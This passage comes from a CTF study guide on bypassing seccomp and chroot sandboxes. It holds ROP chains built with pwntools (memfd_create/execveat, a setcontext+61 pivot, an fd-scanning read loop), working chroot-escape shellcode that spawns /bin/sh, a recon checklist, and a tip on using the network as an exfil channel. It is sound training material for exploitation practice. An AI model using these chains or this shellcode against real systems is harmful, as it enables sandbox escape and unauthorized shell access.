# 1. memfd_create -> fd
# 2. write shellcode to fd
# 3. execveat(fd, "", NULL, NULL, AT_EMPTY_PATH)
rop.raw(pop_rax) ; rop.raw(319)                   # memfd_create
rop.raw(pop_rdi) ; rop.raw(empty_str_addr)
rop.raw(pop_rsi) ; rop.raw(0)
rop.raw(syscall)
# fd in rax; write code; then:
rop.raw(pop_rax) ; rop.raw(322)                   # execveat
rop.raw(pop_rdi) ; rop.raw(3)                     # fd
rop.raw(pop_rsi) ; rop.raw(empty_str_addr)        # ""
rop.raw(pop_rdx) ; rop.raw(0)
rop.raw(pop_rcx) ; rop.raw(0)
rop.raw(pop_r8)  ; rop.raw(0x1000)                # AT_EMPTY_PATH
rop.raw(syscall)
```

### 18.10 setcontext+61 bootstrap

```python
fake_uctx_addr = bss + 0x100

ucontext = bytearray(0x200)
ucontext[0xa0:0xa8] = p64(stack_pivot_target)     # rsp → ORW ROP chain
ucontext[0xa8:0xb0] = p64(ret_gadget)             # rip → "ret" → consumes RSP

# Use arbitrary write primitive to:
#   1. Place ORW ROP chain at stack_pivot_target.
#   2. Place ucontext bytes at fake_uctx_addr.
#   3. Set rdx = fake_uctx_addr.
#   4. Jump to setcontext+61.
```

### 18.11 Read pre-opened fd scan

```python
# When you can't open, scan FDs:
for fd in range(0, 30):
    rop.read(fd, bss, 0x100)
    rop.write(1, bss, 0x100)
```

### 18.12 chroot escape shellcode

```python
shellcode = asm('''
    /* mkdir("a", 0755) */
    push 'a'
    mov rdi, rsp
    mov rsi, 0755
    mov rax, 83
    syscall

    /* chroot("a") */
    mov rdi, rsp
    mov rax, 161
    syscall

    /* chdir("..") loop 100 times */
    push 0x2e2e
    mov rdi, rsp
    mov rcx, 100
loop:
    push rcx
    mov rax, 80
    syscall
    pop rcx
    loop loop

    /* chroot(".") */
    push 0x2e
    mov rdi, rsp
    mov rax, 161
    syscall

    /* chdir("/") */
    push 0x2f
    mov rdi, rsp
    mov rax, 80
    syscall

    /* execve("/bin/sh") */
    mov rbx, 0x68732f6e69622f
    push 0
    push rbx
    mov rdi, rsp
    xor rsi, rsi
    xor rdx, rdx
    mov rax, 59
    syscall
''')
```

---

## 19. Pre-attack recon checklist

1. **Run `seccomp-tools dump ./chal`** — read filter line-by-line.
2. **Identify the syscall whitelist/blacklist.**
3. **Check architecture enforcement** — can int 0x80 escape?
4. **Find `/flag` path** — challenge description / strings in binary / brute-force common paths.
5. **Identify what RCE primitive you already have** (BoF → ROP, UAF → arbitrary write, FSB → write).
6. **Pick ORW path**:
   - Standard (open/read/write).
   - openat substitution.
   - sendfile/splice substitution.
   - mmap of file.
7. **Find ROP gadgets**: `pop rax`, `pop rdi/rsi/rdx`, `syscall`, optional `mov rdi, rax`.
8. **Determine flag string location**: in binary? Write via read first?
9. **Test ORW locally** with a known-good flag file.
10. **Switch to remote** with the same payload.

---

## 20. Common gotchas & one-liners

- **`seccomp-tools dump`** is the FIRST thing to run.
- **`AT_FDCWD = -100`** (`0xffffffffffffff9c` in 64-bit unsigned).
- **`O_RDONLY = 0`** — just `xor rsi, rsi`.
- **After `open`, fd is in rax** — need `mov rdi, rax; ret` or assume fd=3.
- **`/flag` little-endian** = `0x67616c662f` (5 bytes: `/`, `f`, `l`, `a`, `g`).
- **`/flag.txt`** = needs 8 bytes, use `mov rax, "/flag.tx"` + `push 't'` etc.
- **For ORW**: read into a known-writable buffer (.bss or stack), not into `.rodata`.
- **Always verify your shellcode** with `print(disasm(shellcode))` before sending.
- **`shellcraft.amd64.linux.readfile('/flag', 1)`** is the lazy one-liner.
- **`int 0x80` bypass requires arch check to be missing** — confirm in `seccomp-tools dump`.
- **`execveat` syscall (#322)** is the #1 most-forgotten — try it first!
- **Combine `int 0x80` with 32-bit syscall numbers** — DIFFERENT from x86_64 numbers!
- **`fd=3` is fragile** if other files opened first — best to grab rax after open.
- **`sendfile` writes from `in_fd` to `out_fd`** with count bytes — perfect when `write` blocked.
- **`memfd_create` makes anonymous file in memory** — useful when you need a writable executable region.
- **For static binaries**: gadgets in the binary itself are plenty; libc not needed.
- **setcontext+61 offset** varies per glibc — find via `objdump -d libc.so.6 | grep -A 50 setcontext`.
- **For seccomp with libseccomp**: source code may reveal exact allowed syscalls.
- **In `strace`**: `+++ killed by SIGSYS +++` means seccomp blocked the syscall.
- **In `strace`**: `+++ killed by SIGKILL +++` means filter set to KILL.
- **`seccomp_init(SCMP_ACT_KILL)`** + adds = whitelist mode.
- **`seccomp_init(SCMP_ACT_ALLOW)`** + adds = blacklist mode.
- **Forgot `close(fd)`** — usually safe; fd resources cleaned at exit.
- **`exit` syscall is universally allowed** — always end your chain cleanly to avoid SIGSEGV after success.
- **For `chroot` jails (not seccomp)**: classic chdir trick.
- **For network sandboxes**: use the network connection as your exfil channel.
- **`pwninit`** also helps for sandbox challenges (libc patching).
- **Read `/proc/self/syscall_filter`** if accessible — Linux 5.10+ exposes some seccomp info.

---

## 21. Sources / further reading

- **pwn.college** — Sandbox / Seccomp module. **The best free seccomp learning resource.**
- **Nightmare** (guyinatuxedo.github.io) — sandbox section.
- **seccomp-tools GitHub** (david942j/seccomp-tools) — README is essential.
- **man 2 seccomp / man 2 prctl** — kernel docs.
- **Linux kernel source `kernel/seccomp.c`** — read the canonical filter logic.
- **Pwntools shellcraft docs** — every architecture, every common shellcode.
- **CTFtime tag "seccomp" / "sandbox"** writeups.
- **PicoCTF**, **OverTheWire**, **pwnable.tw**, **pwnable.kr** — sandbox challenges.
- **HackTheBox** — search "seccomp", "sandbox", "ORW".
- **AngelBoy HITCON training** — seccomp module (Chinese + slides).
- **`/usr/include/asm/unistd_64.h` and `/usr/include/asm/unistd_32.h`** — full syscall tables.
- **GTFOBins** — for any binary you might exec, what privilege escalation comes free.
- **kernel-recipes / Linux Plumbers Conference** talks on seccomp internals.
- **DEF CON / Black Hat presentations on container escape** — Docker, K8s.
- **0xTRY blog / Pepe Berba writeups** — modern sandbox CTF chains.

---

**Print this. Drill the §2 filter-dump + §4 ORW shellcraft + §5 ORW ROP template until you can read a filter, identify the allowed syscalls, and build a working chain in under 15 minutes. Hard sandbox CTF = the same ORW you already know, with one syscall substituted (openat for open, sendfile for write, etc.). `seccomp-tools dump ./chal` is your #1 command. `shellcraft.amd64.linux.cat('/flag')` is your #1 shellcode.**
